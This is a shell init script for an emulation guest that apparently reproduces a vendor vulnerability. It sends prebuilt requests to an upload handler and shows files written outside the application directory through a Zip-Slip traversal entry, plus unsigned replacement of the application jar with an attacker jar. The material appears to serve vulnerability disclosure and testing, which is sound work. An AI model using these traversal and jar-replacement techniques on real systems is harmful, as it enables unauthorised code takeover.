#!/bin/sh
# /init of the disposable B15-04 emulation guest (ARM virt, Debian 6.1 armmp kernel, armhf OpenJDK 17).
# It feeds the requests built by poc/poc.py to the unmodified vendor handler inside wsmeasure.jar
# (see UploadHarness.java) and prints the observable effects on the serial console.
export PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/lib/jvm/java-17-openjdk-armhf/bin
export HOME=/root LANG=C TZ=UTC JAVA_HOME=/usr/lib/jvm/java-17-openjdk-armhf
/bin/busybox mount -t devtmpfs devtmpfs /dev
exec </dev/console >/dev/console 2>&1
/bin/busybox --install -s
mount -t proc proc /proc
mount -t sysfs sysfs /sys
hostname b15-04
echo "== B15-04 guest: $(uname -srm) =="
java -version 2>&1
J="java -Xmx320m -XX:ActiveProcessorCount=2 -XX:-UsePerfData -Djava.io.tmpdir=/tmp -cp /harness/harness.jar:/opt/wsmeasure/wsmeasure.jar UploadHarness"
cd /opt/wsmeasure || poweroff -f
mkdir -p plugins
echo "== [0] application directory before the test =="
ls -la /opt/wsmeasure /opt/wsmeasure/plugins
sha256sum /vendor/wsmeasure.jar wsmeasure.jar

echo
echo "########## [1] POST /x/raw?upload  filename=evil.zip  (Zip-Slip entry: evil/../../../../../../../../tmp/B15-04_ZIPSLIP_PROOF.txt)"
$J wsmeasure.jar /harness/req1_zipslip.http
echo "== [1] result: files outside the application directory =="
ls -la /tmp
echo "--- cat /tmp/B15-04_ZIPSLIP_PROOF.txt ---"
cat /tmp/B15-04_ZIPSLIP_PROOF.txt
ls -la /opt/wsmeasure/plugins

echo
echo "########## [2] POST /x/raw?upload  filename=wsmeasure.jar  (attacker jar, wsmeasure.manifest checkpoint=14 < 15)"
$J wsmeasure.jar /harness/req2_jar_cp14.http
echo "== [2] result =="
sha256sum wsmeasure.jar
ls -la /opt/wsmeasure

echo
echo "########## [3] POST /x/raw?upload  filename=wsmeasure.jar  (same attacker jar, checkpoint=999999)"
$J wsmeasure.jar /harness/req3_jar_cp999999.http
echo "== [3] result: wsmeasure.jar replaced, no signature/PIN/admin involved =="
sha256sum /vendor/wsmeasure.jar wsmeasure.jar
ls -la /opt/wsmeasure
echo "--- unzip -p wsmeasure.jar wsmeasure.manifest ---"
unzip -p wsmeasure.jar wsmeasure.manifest
echo "--- unzip -p wsmeasure.jar B15-04-ATTACKER-CONTROLLED.txt ---"
unzip -p wsmeasure.jar B15-04-ATTACKER-CONTROLLED.txt

echo
echo "== restore pristine vendor jar; remove leftover plugins/evil =="
cp /vendor/wsmeasure.jar wsmeasure.jar
rm -rf /opt/wsmeasure/plugins/evil
sha256sum wsmeasure.jar

echo
echo "########## [4] POST /x/raw?upload  filename=evil.zip  (entry evil/../../wsmeasure.jar = the checkpoint=14 jar that [2] rejected)"
$J wsmeasure.jar /harness/req4_zipjar_cp14.http
echo "== [4] result =="
sha256sum /vendor/wsmeasure.jar wsmeasure.jar
ls -la /opt/wsmeasure
echo "--- unzip -p wsmeasure.jar wsmeasure.manifest ---"
unzip -p wsmeasure.jar wsmeasure.manifest
echo
echo "== END OF B15-04 EMULATION =="
poweroff -f
